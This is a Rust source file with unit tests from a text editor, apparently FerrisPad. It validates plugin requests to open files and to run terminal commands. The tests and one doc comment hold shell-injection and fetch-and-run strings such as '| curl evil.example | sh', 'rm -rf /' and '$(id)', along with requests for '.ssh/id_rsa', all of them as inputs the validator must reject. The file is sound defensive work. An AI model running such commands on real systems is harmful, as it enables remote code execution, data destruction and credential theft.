//! Free functions for processing plugin hook results.
//!
//! Extracted from AppState to be callable from both AppState and WidgetController.

use fltk::app::Sender;

use crate::app::controllers::tabs::TabManager;
use crate::app::controllers::view::ViewController;
use crate::app::domain::document::{Document, ViewedDocument};
use crate::app::domain::messages::Message;
use crate::app::infrastructure::buffer::{Change, ChangeLimits};
use crate::app::plugins::{Diagnostic, HookResult, TerminalViewRequest, WidgetManager};
use crate::ui::toast::ToastLevel;

/// Bundles the mutable references needed by hook/lint result processing.
pub struct HookContext<'a> {
    pub tab_manager: &'a mut TabManager,
    pub view: &'a mut ViewController,
    pub widget_manager: &'a mut WidgetManager,
    pub sender: Sender<Message>,
    /// Approved commands for the source plugin (used by terminal_view security check).
    pub approved_commands: Vec<String>,
}

impl HookContext<'_> {
    /// Kept by the document they are about at once: when the message is
    /// handled, its tab can be closed and another one active (T0271).
    fn show_diagnostics(&mut self, diagnostics: Vec<Diagnostic>) {
        if let Some(doc) = self.tab_manager.active_doc_mut() {
            doc.set_diagnostics(diagnostics);
        }
        self.sender.send(Message::DiagnosticsUpdate);
    }
}

/// Process the result from a plugin hook (diagnostics, annotations, status message, open_file, clipboard, goto_line).
/// `limits` are those of its modified content. Returns the path of the file
/// that was asked to open, if it may.
pub fn dispatch_hook_result(
    result: HookResult,
    plugin_name: &str,
    ctx: &mut HookContext<'_>,
    limits: ChangeLimits,
) -> Option<String> {
    // Handle modified content (for format actions)
    let mut refused = false;
    let mut warning = None;
    if let Some(modified_content) = result.modified_content
        && let Some(doc) = ctx.tab_manager.active_doc()
    {
        match doc.text_from_plugin(modified_content) {
            Ok(text) => {
                let mut buf = doc.buffer.clone();
                let change = ctx.view.change_text(&mut buf, &text, limits);
                refused = change == Change::Refused;
                warning = change.warning();
                if !refused {
                    ctx.tab_manager.bring_to_front();
                }
            }
            Err(why) => {
                refused = true;
                warning = Some(why);
            }
        }
    }

    // Update diagnostics — send even when empty if a lint plugin ran,
    // so the diagnostic panel shows "All checks passed"
    if !result.diagnostics.is_empty() || result.had_lint_results {
        ctx.show_diagnostics(result.diagnostics);
    }

    // Update line annotations
    if !result.line_annotations.is_empty() {
        ctx.sender
            .send(Message::AnnotationsUpdate(result.line_annotations));
    }

    // Show status message
    let source = toast_source(plugin_name, result.source_plugin.as_deref()).to_string();
    // Not of a text that was refused: it would tell of what was not done.
    if let Some(status) = result.status_message
        && !refused
    {
        ctx.sender.send(Message::ToastShow(
            status.level,
            plugin_toast_text(&source, &status.text),
        ));
    }
    // After the plugin's message: there is one toast, and the last one stays.
    if let Some(warning) = warning {
        ctx.sender
            .send(Message::ToastShow(ToastLevel::Warning, warning));
    }

    // Handle open_file request with security validation
    let mut opens = None;
    if let Some(ref file_path) = result.open_file {
        use crate::app::plugins::security::find_project_root;

        // Determine project root from current document
        let project_root = ctx
            .tab_manager
            .active_doc()
            .and_then(|d| d.file_path.as_ref())
            .and_then(|p| find_project_root(std::path::Path::new(p)));

        match approve_open_file(file_path, project_root.as_deref()) {
            Some(path) => {
                eprintln!("[plugin:{}] open_file approved: {}", plugin_name, path);
                ctx.sender.send(Message::DeferredOpenFile(path.clone()));
                opens = Some(path);
            }
            None => {
                eprintln!(
                    "[plugin:security] open_file BLOCKED for '{}': '{}'",
                    plugin_name, file_path
                );
            }
        }
    }

    // Handle clipboard_text request
    if let Some(ref text) = result.clipboard_text {
        crate::app::infrastructure::platform::copy_to_clipboard(text);
    }

    // Handle goto_line request
    if let Some(line) = result.goto_line
        && let Some(doc) = ctx.tab_manager.active_doc()
    {
        let buf = doc.buffer.clone();
        ctx.view.goto_line(&buf, line);
        ctx.tab_manager.bring_line_to_front();
    }
    opens
}

/// What a plugin's `open_file` request may open (T0090): a path to an
/// existing file inside the active document's project root, or `None` to
/// block it.
///
/// The check is the sandbox's physical rule (`validate_path`, plus "is an
/// existing file"). What is opened is the request anchored at the root as
/// given: `root/raw` for a relative request, the absolute request itself.
/// Never the raw relative string (it would resolve against the process cwd)
/// and never the canonical path: `root` comes from the active document's
/// path as the user opened it, so the opened path has the same form as the
/// user's other tabs (no `\\?\` prefix on Windows, no `/real/…` for a
/// symlinked `/home/u/link/…` on Unix) and tab de-duplication keeps working.
/// The kernel resolves it to the file that was checked; only a swap between
/// check and open (TOCTOU, out of scope) could differ.
///
/// Without a project root (untitled document, file outside any project) the
/// request is refused: there is nothing to confine it to, like every other
/// plugin filesystem API.
pub(crate) fn approve_open_file(
    file_path: &str,
    project_root: Option<&std::path::Path>,
) -> Option<String> {
    use crate::app::plugins::security::{PathValidation, validate_path};
    let root = project_root?;
    match validate_path(file_path, root) {
        PathValidation::Valid(physical) if physical.is_file() => {
            let requested = std::path::Path::new(file_path);
            let anchored = if requested.is_absolute() {
                requested.to_path_buf()
            } else {
                root.join(requested)
            };
            Some(anchored.to_string_lossy().into_owned())
        }
        _ => None,
    }
}

/// Process lint result from plugin hook: send diagnostics, annotations, and toast.
pub fn dispatch_lint_result(result: HookResult, ctx: &mut HookContext<'_>) {
    // Process any widget requests (e.g., tree view updates from on_document_lint)
    process_widget_requests(
        &result,
        "",
        &ctx.approved_commands,
        ctx.tab_manager.active_doc().map(Document::viewed),
        ctx.widget_manager,
        ctx.sender,
    );

    // Only send diagnostics if at least one plugin actually linted this file.
    if result.had_lint_results {
        ctx.show_diagnostics(result.diagnostics);

        // Update or clear annotations
        if !result.line_annotations.is_empty() {
            ctx.sender
                .send(Message::AnnotationsUpdate(result.line_annotations));
        } else {
            // Clear any existing annotations when no issues found
            ctx.sender.send(Message::AnnotationsClear);
        }
    }

    if let Some(status) = result.status_message {
        let source = result.source_plugin.as_deref().unwrap_or("");
        ctx.sender.send(Message::ToastShow(
            status.level,
            plugin_toast_text(source, &status.text),
        ));
    }
}

/// The plugin a hook result's toast names: the dispatcher's plugin, else
/// the result's own source (broadcast hooks pass no name), else none.
fn toast_source<'a>(plugin_name: &'a str, source_plugin: Option<&'a str>) -> &'a str {
    if plugin_name.is_empty() {
        source_plugin.unwrap_or("")
    } else {
        plugin_name
    }
}

/// The toast text for a plugin's status message: prefixed with the plugin's
/// name, so it cannot pose as FerrisPad's own (T0173).
pub(crate) fn plugin_toast_text(plugin_name: &str, text: &str) -> String {
    if plugin_name.is_empty() {
        format!("Plugin: {text}")
    } else {
        format!(
            "{}: {}",
            crate::app::plugins::plugin_display_name(plugin_name),
            text
        )
    }
}

/// Process widget requests (split view, tree view, terminal view) from a hook result.
///
/// `approved_commands` is the plugin's list of user-approved commands.
/// Terminal view requests are only allowed if the command is in this list.
/// `document` is the one that the hook was called for. A split view is about it,
/// or about the file that its plugin asks to open with it. Returns the split
/// view's session.
pub fn process_widget_requests(
    result: &HookResult,
    plugin_name: &str,
    approved_commands: &[String],
    document: Option<ViewedDocument>,
    widget_manager: &mut WidgetManager,
    sender: Sender<Message>,
) -> Option<u32> {
    // Use source_plugin from broadcast hooks when caller passes ""
    let effective_name = if plugin_name.is_empty() {
        result.source_plugin.as_deref().unwrap_or("")
    } else {
        plugin_name
    };

    // Check for split view request
    let mut split_view = None;
    if let Some(ref split_request) = result.split_view
        && split_request.is_valid()
    {
        let session_id = widget_manager.create_split_view_session(effective_name, document);
        if let Some(file) = &result.view_file {
            widget_manager.wait_for_file(session_id, file);
        }
        split_view = Some(session_id);
        sender.send(Message::SplitViewShow {
            session_id,
            plugin_name: effective_name.to_string(),
            request: split_request.clone(),
        });
    }

    // Check for tree view request
    if let Some(ref tree_request) = result.tree_view
        && tree_request.is_valid()
    {
        let session_id =
            widget_manager.create_tree_view_session(effective_name, tree_request.persistent);
        sender.send(Message::TreeViewShow {
            session_id,
            plugin_name: effective_name.to_string(),
            request: tree_request.clone(),
        });
    }

    // Check for terminal view request — with security checks
    if let Some(ref terminal_request) = result.terminal_view
        && terminal_request.is_valid()
    {
        // Every field of a plugin terminal_view request is untrusted. Fail
        // closed on anything that isn't an approved, metacharacter-free
        // command with metacharacter-free args and working_dir.
        if let Err(reason) = validate_terminal_request(terminal_request, approved_commands) {
            eprintln!(
                "[plugin:security] '{}' terminal_view blocked: {}",
                effective_name, reason
            );
            sender.send(Message::ToastShow(
                ToastLevel::Error,
                format!("Plugin '{}': terminal blocked ({})", effective_name, reason),
            ));
            return split_view;
        }

        // Reuse existing terminal view session if one exists
        let session_id = if let Some(existing_id) = widget_manager.any_terminal_view_session() {
            existing_id
        } else {
            widget_manager.create_terminal_view_session(effective_name, terminal_request.persistent)
        };
        sender.send(Message::TerminalViewShow {
            session_id,
            plugin_name: effective_name.to_string(),
            request: terminal_request.clone(),
        });
    }
    split_view
}

/// Fail-closed security gate for a plugin-issued `terminal_view` request.
///
/// Returns `Ok(())` only when the command is on the plugin's user-approved
/// list and neither the command, its arguments, nor an explicit working
/// directory contain shell metacharacters. Every rejection carries a
/// human-readable reason.
///
/// Plugin input is untrusted: this is the gate that stops a plugin granted one
/// benign command (e.g. `git`) from smuggling `git status; curl x | sh` in
/// through unchecked `args`.
fn validate_terminal_request(
    request: &TerminalViewRequest,
    approved_commands: &[String],
) -> Result<(), String> {
    use crate::app::plugins::security::validate_command_arg;

    // Raw shell access (command = None) is never allowed for plugins.
    let Some(cmd) = request.command.as_deref() else {
        return Err("default shell terminal is not allowed for plugins".to_string());
    };

    // The command name must be free of shell metacharacters...
    validate_command_arg(cmd).map_err(|e| format!("command '{}' rejected: {}", cmd, e))?;

    // ...and a bare program name, looked up on PATH (T0094). A terminal
    // request has no project root to anchor or confine a path to, and no
    // official plugin needs one.
    if !crate::app::plugins::security::is_bare_program(cmd) {
        return Err(format!(
            "command '{}' must be a bare program name (looked up on PATH)",
            cmd
        ));
    }

    // ...and on the plugin's user-approved list.
    let cmd_basename = std::path::Path::new(cmd)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(cmd);
    if !approved_commands
        .iter()
        .any(|c| c == cmd_basename || c == cmd)
    {
        return Err(format!("command '{}' not approved", cmd_basename));
    }

    // Every argument is untrusted and must clear the same metacharacter gate.
    // This is the hole that allowed shell injection through an approved command.
    for arg in &request.args {
        validate_command_arg(arg).map_err(|e| format!("argument '{}' rejected: {}", arg, e))?;
    }

    // A plugin-supplied working directory must also be metacharacter-free. When
    // the plugin leaves it unset, FerrisPad fills in the discovered project root
    // later — that trusted path is not subject to this check.
    if let Some(dir) = request.working_dir.as_deref() {
        validate_command_arg(dir).map_err(|e| format!("working_dir '{}' rejected: {}", dir, e))?;
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    // ── T0094: terminal_view programs are bare names only ────────────

    #[test]
    fn terminal_request_program_must_be_a_bare_name() {
        let approved = vec!["ruff".to_string()];
        for path in ["/tmp/x/ruff", "tools/ruff", "./ruff", "C:/x/ruff"] {
            let r = validate_terminal_request(&req(Some(path), &[], None), &approved);
            assert!(r.is_err(), "{path} must be refused: {r:?}");
        }
        assert!(validate_terminal_request(&req(Some("ruff"), &[], None), &approved).is_ok());
    }

    // ── T0090: plugin open_file requests ─────────────────────────────

    #[test]
    fn hook_open_file_opens_the_validated_path_not_the_raw_one() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir(root.join("src")).unwrap();
        std::fs::write(root.join("src/main.rs"), "fn main() {}").unwrap();
        // A relative path must not reach the opener as-is: it would resolve
        // against the process cwd, not the project root. It is anchored at
        // the root as given, never canonicalized (no `\\?\` on Windows).
        let anchored = root.join("src/main.rs").to_string_lossy().into_owned();
        let opened = approve_open_file("src/main.rs", Some(root));
        assert_eq!(opened.as_deref(), Some(anchored.as_str()));
        assert!(!anchored.starts_with(r"\\?\"));
        // An absolute request inside the root is passed on unchanged.
        assert_eq!(approve_open_file(&anchored, Some(root)), Some(anchored));
    }

    /// The project reached through a symlinked directory: the opened path keeps
    /// the alias form the user's tabs use, so `TabManager::find_file` (an
    /// exact string compare) finds the already-open tab instead of opening a
    /// duplicate. (Asserted on the string: building a `TabManager` would touch
    /// FLTK, which unit tests avoid.)
    #[cfg(unix)]
    #[test]
    fn hook_open_file_keeps_the_root_alias_form() {
        let dir = tempfile::tempdir().unwrap();
        let real = dir.path().join("real");
        std::fs::create_dir_all(real.join("src")).unwrap();
        std::fs::write(real.join("src/main.rs"), "fn main() {}").unwrap();
        let alias = dir.path().join("alias");
        std::os::unix::fs::symlink(&real, &alias).unwrap();
        // The path of the tab the user opened (File → Open through the alias).
        let open_tab = alias.join("src/main.rs").to_string_lossy().into_owned();
        assert_eq!(
            approve_open_file("src/main.rs", Some(&alias)).as_deref(),
            Some(open_tab.as_str())
        );
        assert_eq!(
            approve_open_file(&open_tab, Some(&alias)).as_deref(),
            Some(open_tab.as_str())
        );
    }

    #[test]
    fn hook_open_file_refuses_paths_that_are_not_existing_files_in_root() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        // `.ssh/id_rsa` does not exist under the root: with FerrisPad started
        // from $HOME the raw string would open ~/.ssh/id_rsa.
        assert_eq!(approve_open_file(".ssh/id_rsa", Some(root)), None);
        assert_eq!(approve_open_file(".bashrc", Some(root)), None);
        std::fs::create_dir(root.join("dir")).unwrap();
        assert_eq!(approve_open_file("dir", Some(root)), None, "not a file");
        assert_eq!(approve_open_file("/etc/hostname", Some(root)), None);
    }

    #[test]
    fn hook_open_file_without_project_root_is_refused() {
        assert_eq!(approve_open_file("/etc/hostname", None), None);
        assert_eq!(approve_open_file(".ssh/id_rsa", None), None);
    }

    fn req(command: Option<&str>, args: &[&str], working_dir: Option<&str>) -> TerminalViewRequest {
        TerminalViewRequest {
            title: "t".to_string(),
            command: command.map(str::to_string),
            args: args.iter().map(|s| s.to_string()).collect(),
            working_dir: working_dir.map(str::to_string),
            persistent: false,
        }
    }

    #[test]
    fn approved_clean_command_is_allowed() {
        let request = req(Some("git"), &["status"], None);
        assert!(validate_terminal_request(&request, &["git".to_string()]).is_ok());
    }

    #[test]
    fn unapproved_command_is_rejected() {
        let request = req(Some("rm"), &["-rf", "/"], None);
        assert!(validate_terminal_request(&request, &["git".to_string()]).is_err());
    }

    #[test]
    fn default_shell_command_none_is_rejected() {
        let request = req(None, &[], None);
        assert!(validate_terminal_request(&request, &["git".to_string()]).is_err());
    }

    #[test]
    fn metacharacters_in_command_name_are_rejected() {
        let request = req(Some("git; id"), &[], None);
        assert!(validate_terminal_request(&request, &["git".to_string()]).is_err());
    }

    // Regression (T0001, audit S3): a plugin granted the single approved command
    // `git` must NOT be able to smuggle shell code through an argument. Before
    // the fix `args` were passed through unchecked and `pty.rs` ran them via
    // `$SHELL -lc "<git status; touch pwned>"` — full RCE.
    #[test]
    fn shell_injection_in_args_is_rejected() {
        let request = req(Some("git"), &["status; touch /tmp/ferrispad_pwned"], None);
        assert!(
            validate_terminal_request(&request, &["git".to_string()]).is_err(),
            "injected shell metacharacters in args must be rejected"
        );
    }

    #[test]
    fn pipe_injection_in_args_is_rejected() {
        let request = req(Some("git"), &["log", "| curl evil.example | sh"], None);
        assert!(validate_terminal_request(&request, &["git".to_string()]).is_err());
    }

    #[test]
    fn shell_injection_in_working_dir_is_rejected() {
        let request = req(Some("git"), &["status"], Some("/tmp/$(id)"));
        assert!(validate_terminal_request(&request, &["git".to_string()]).is_err());
    }

    /// T0173: a plugin's status message names its plugin, so it
    /// cannot pose as FerrisPad's own ("FerrisPad: update installed").
    #[test]
    fn plugin_toast_names_its_plugin() {
        let text = plugin_toast_text("git-diff", "FerrisPad: update installed");
        assert!(text.starts_with("Git Diff: "), "{text:?}");
        assert!(text.ends_with("FerrisPad: update installed"), "{text:?}");
    }

    /// Broadcast hooks call the dispatcher with no plugin name; the result's
    /// own source names the plugin then.
    #[test]
    fn toast_names_the_broadcast_source() {
        assert_eq!(toast_source("", Some("git-diff")), "git-diff");
        assert_eq!(toast_source("lint", Some("git-diff")), "lint");
        assert_eq!(toast_source("", None), "");
    }
}
